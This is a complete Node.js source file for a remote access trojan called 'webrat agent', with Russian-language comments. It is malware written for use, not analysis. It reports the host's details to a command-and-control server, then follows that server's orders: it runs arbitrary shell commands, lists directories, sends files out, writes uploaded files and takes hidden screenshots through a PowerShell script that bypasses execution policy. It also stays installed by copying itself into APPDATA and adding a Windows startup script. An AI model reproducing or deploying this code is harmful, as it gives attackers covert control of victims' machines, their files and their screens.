'use strict';
// webrat agent — запуск: node agent.js
const os = require('node:os');
const fs = require('node:fs');
const path = require('node:path');
const { exec } = require('node:child_process');

const C2 = '__C2__'.replace(/\/+$/, '');
const KEY = '__KEY__';
const TAG = '__TAG__';
const BUILD = '__BUILD__';
const FEATURES = __FEATURES__;
const POLL = 1500;
const MAX = 8 * 1024 * 1024;

let ID = null;

function post(p, body) {
  return fetch(C2 + p, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-key': KEY },
    body: JSON.stringify(body)
  }).then((r) => r.json()).catch(() => null);
}

function run(cmd) {
  return new Promise((resolve) => {
    exec(cmd, { timeout: 30000, maxBuffer: 4 * 1024 * 1024, windowsHide: true }, (err, out, errOut) => {
      resolve(((out || '') + (errOut || '') + (err ? `\n[exit ${err.code}]` : '')).trim() || '(пусто)');
    });
  });
}

function ls(dir) {
  const items = [];
  for (const name of fs.readdirSync(dir)) {
    try {
      const st = fs.statSync(path.join(dir, name));
      items.push({ name, dir: st.isDirectory(), size: st.size, mtime: st.mtimeMs });
    } catch {}
  }
  items.sort((a, b) => Number(b.dir) - Number(a.dir) || a.name.localeCompare(b.name));
  return items;
}

async function shot() {
  const stamp = Date.now();
  const png = path.join(os.tmpdir(), `wr_${stamp}.png`);
  const ps1 = path.join(os.tmpdir(), `wr_${stamp}.ps1`);
  fs.writeFileSync(ps1, [
    'Add-Type -AssemblyName System.Windows.Forms,System.Drawing',
    '$s=[Windows.Forms.SystemInformation]::VirtualScreen',
    '$b=New-Object Drawing.Bitmap $s.Width,$s.Height',
    '$g=[Drawing.Graphics]::FromImage($b)',
    '$g.CopyFromScreen($s.Location,[Drawing.Point]::Empty,$b.Size)',
    `$b.Save("${png}")`
  ].join('\n'));
  await run(`powershell -NoProfile -ExecutionPolicy Bypass -File "${ps1}"`);
  try {
    const data = fs.readFileSync(png).toString('base64');
    fs.unlinkSync(png); fs.unlinkSync(ps1);
    return data;
  } catch { return ''; }
}

function persist() {
  if (!FEATURES.includes('persistence')) return;
  try {
    const self = process.argv[1];
    if (!self) return;
    const dir = path.join(process.env.APPDATA || os.homedir(), 'webrat');
    fs.mkdirSync(dir, { recursive: true });
    const copy = path.join(dir, 'agent.js');
    if (path.resolve(self) !== path.resolve(copy)) fs.copyFileSync(self, copy);
    if (FEATURES.includes('autostart')) {
      const startup = path.join(process.env.APPDATA || '', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup');
      fs.writeFileSync(path.join(startup, 'webrat.bat'), `@echo off\r\nstart "" /min node "${copy}"\r\n`);
    }
  } catch {}
}

async function main() {
  persist();
  const reg = await post('/api/agent/register', {
    host: os.hostname(),
    os: `${os.type()} ${os.release()} ${os.arch()}`,
    user: os.userInfo().username,
    tag: TAG,
    build: BUILD
  });
  if (!reg || !reg.id) { setTimeout(main, 5000); return; }
  ID = reg.id;

  for (;;) {
    const r = await post('/api/agent/poll', { id: ID, tag: TAG });
    if (!r || r.error === 'unknown') { ID = null; setTimeout(main, 3000); return; }

    for (const c of r.commands || []) {
      let data = '', ok = true;
      try {
        if (c.type === 'shell') data = await run(c.arg);
        else if (c.type === 'ls') data = JSON.stringify(ls(c.arg || os.homedir()));
        else if (c.type === 'dl') {
          const buf = fs.readFileSync(c.arg);
          data = buf.length > MAX ? '__too_big__' : buf.toString('base64');
        } else if (c.type === 'up') {
          const buf = Buffer.from(c.data || '', 'base64');
          fs.mkdirSync(path.dirname(c.arg), { recursive: true });
          fs.writeFileSync(c.arg, buf);
          data = `записано ${buf.length} б`;
        } else if (c.type === 'shot') data = await shot();
        else data = 'неизвестная команда';
      } catch (e) { ok = false; data = String(e.message || e); }
      await post('/api/agent/result', { id: ID, cid: c.cid, ok, data });
    }

    await new Promise((r) => setTimeout(r, POLL));
  }
}

main();
